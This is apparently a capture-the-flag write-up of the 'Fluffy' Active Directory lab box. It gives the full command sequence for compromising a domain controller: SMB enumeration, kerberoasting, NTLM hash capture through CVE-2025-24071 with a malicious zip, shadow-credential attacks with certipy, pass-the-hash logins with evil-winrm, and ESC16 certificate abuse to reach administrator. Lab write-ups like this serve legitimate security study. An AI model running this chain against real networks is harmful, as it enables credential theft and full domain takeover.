As is common in real life Windows pentests, you will start the Fluffy box with credentials for the following account: j.fleischman / J0elTHEM4n1990!

IP: 10.129.232.88

nmap:

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-03 15:42 -0500
Nmap scan report for 10.129.232.88
Host is up, received echo-reply ttl 127 (0.017s latency).
Not shown: 989 filtered tcp ports (no-response)
PORT     STATE SERVICE       REASON          VERSION
53/tcp   open  domain        syn-ack ttl 127 Simple DNS Plus
88/tcp   open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-12-04 03:39:17Z)
139/tcp  open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
|_ssl-date: 2026-12-04T03:40:17+00:00; +6h56m22s from scanner time.
445/tcp  open  microsoft-ds? syn-ack ttl 127
464/tcp  open  kpasswd5?     syn-ack ttl 127
593/tcp  open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
|_ssl-date: 2026-12-04T03:40:18+00:00; +6h56m22s from scanner time.
3268/tcp open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-04T03:40:17+00:00; +6h56m22s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
3269/tcp open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fluffy.htb, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC01.fluffy.htb, DNS:fluffy.htb, DNS:FLUFFY
| Not valid before: 2026-04-30T16:09:59
|_Not valid after:  2106-04-30T16:09:59
|_ssl-date: 2026-12-04T03:40:17+00:00; +6h56m23s from scanner time.
5985/tcp open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| smb2-time: 
|   date: 2026-12-04T03:40:01
|_  start_date: N/A
|_clock-skew: mean: 6h56m22s, deviation: 0s, median: 6h56m21s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 72.40 seconds
```



since this box is a assumed breach, we see smb on 445 so we try to enumerated with the creds
```bash
nxc smb 10.129.232.88 -u 'j.fleischman' -p 'J0elTHEM4n1990!'
```

![](<images/Pasted image 20261203154621.png>)

perfect we see that they are valid creds enumerate the shares

```bash
nxc smb 10.129.232.88 -u 'j.fleischman' -p 'J0elTHEM4n1990!' --shares
```

![](<images/Screenshot 2026-12-03 154800.png>)


interesting the IT share has quite a lot 

![](<images/Pasted image 20261203155432.png>)


we also run some kerberoasting on the box using the creds that we got

```bash
nxc ldap 10.129.232.88 -u j.fleischman -p 'J0elTHEM4n1990!' --kerberoasting output.txt
```

![](<images/Pasted image 20261203162800.png>)

in parallel we can also run rusthound to create a ingest of the AD and examine it on bloodhound


```bash
rusthound-ce --domain fluffy.htb -u j.fleischman -p 'J0elTHEM4n1990!' --zip
```


in the PDF we notice a list of CVEs that might interest us 

![](<images/Pasted image 20261203155724.png>)


our target here is CVE-2025-24071, we come to this conclusion, after reading how the exploit works we need a write perms to a smb share to extract NTLM hashes, looking back at our smb enumeration, we have write access over the IT share and we can attempt to exploit it

using the following poc: https://github.com/BardLaudian/CVE-2025-24071

we create a malicious report.zip and we upload to the IT file share, it then gets unzipped and hits our responder with the NTLM hash of the user that unzipped our malicious file, in this case p.agila

![](<images/Pasted image 20261204144007.png>)


with the hash we can proceed to crack it using hashcat and we get p.agila's password

![](<images/Pasted image 20261204145338.png>)

we can check bloodhound and see p.agila is a member off

![](<images/Pasted image 20261204145639.png>)


what instantly pops out for me we can see that they are apart of service account manager and we can possibly leverage that extract the hashes for the winrm or the ca service account. before we do that we need to add p.agila to the service accounts group, after that we are able to change the password for the service accounts and compromise them.

```bash
bloodyAD -u p.agila -p prometheusx-303 -d fluffy.htb --host 10.129.232.88 add groupmember 'service accounts' p.agila
```

now that p.agila is added to the service accounts group we can then get the tickets for the service accounts using certipy

```bash
certipy-ad shadow auto -u 'p.agila' -p prometheusx-303 -account winrm_svc -dc-ip 10.129.232.88
```

```bash
certipy-ad shadow auto -u 'p.agila' -p prometheusx-303 -account ca_svc -dc-ip 10.129.232.88
```

with both hashes in now we can evil-winrm into the box and grab the user flag and start the privesc

```bash
evil-winrm -i 10.129.232.88 -u winrm_svc -H 33bd09dcd697600edf6b3a7af4875767
```

```bash
certipy-ad find -u ca_svc@fluffy.htb -hashes ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.129.232.88 -stdout -vulnerable
```


checking to see if there are any vulnerable templates we find that we might be able to do esc16
[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'fluffy-DC01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'fluffy-DC01-CA'
[*] Checking web enrollment for CA 'fluffy-DC01-CA' @ 'DC01.fluffy.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : fluffy-DC01-CA
    DNS Name                            : DC01.fluffy.htb
    Certificate Subject                 : CN=fluffy-DC01-CA, DC=fluffy, DC=htb
    Certificate Serial Number           : 3150FA7E60CE28AD4DAE41A1B61D8874
    Certificate Validity Start          : 2025-04-17 16:00:16+00:00
    Certificate Validity End            : 3024-04-17 16:12:16+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Disabled Extensions                 : 1.3.6.1.4.1.311.25.2
    Permissions
      Owner                             : FLUFFY.HTB\Administrators
      Access Rights
        ManageCa                        : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        ManageCertificates              : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        Enroll                          : FLUFFY.HTB\Cert Publishers
                                          FLUFFY.HTB\Administrators
        Read                            : FLUFFY.HTB\Administrators
    [!] Vulnerabilities
      ESC16                             : Security Extension is disabled.
    [*] Remarks
      ESC16                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
Certificate Templates                   : [!] Could not find any certificate templates




to exploit esc16 we have to do the following:

1) we use p.agila to change the UPN of one of the service accounts to administrator in my case I used the ca_svc.


```bash
certipy-ad account -u p.agila -p prometheusx-303 -dc-ip 10.129.232.88 -user ca_svc -upn administrator update 
```

![](<images/Pasted image 20261204155519.png>)

2) with the upn now being administrator we can request the CA a certificate tied to our upn which is now administrator

```bash
certipy-ad req -u ca_svc -hashes ca0f4f9e9eb8a092addf53bb03fc98c8 -ca FLUFFY-DC01-CA -template User -upn administrator -dc-ip 10.129.232.88
```

![](<images/Pasted image 20261204155555.png>)

3) with the administrator.pfx we can attempt to get the admin hash but its going to fail

```bash
certipy-ad auth -dc-ip 10.129.232.88 -pfx administrator.pfx -username administrator -domain fluffy.htb
```

![](<images/Pasted image 20261204155628.png>)

this fails because I believe the CA is trying to match the username to the upn but because its a mismatch it doesn't give us the admin hash.

5) the way to get around this is to revert the upn of the ca_svc account to anything but administrator and it will default back to admin and give us the admin hash
```bash
certipy-ad account -u p.agila -p prometheusx-303 -dc-ip 10.129.232.88 -user ca_svc -upn ca_svc update
```

![](<images/Pasted image 20261204160208.png>)



```bash
certipy-ad auth -dc-ip 10.129.232.88 -pfx administrator.pfx -username administrator -domain fluffy.htb
```


![](<images/Pasted image 20261204160242.png>)


with the admin hash we can now evil-winrm into the box as admin and grab the root flag

```bash
evil-winrm -i 10.129.232.88 -u administrator -H 8da83a3fa618b6e3a00e93f676c92a6e
```

![](<images/Pasted image 20261204160432.png>)


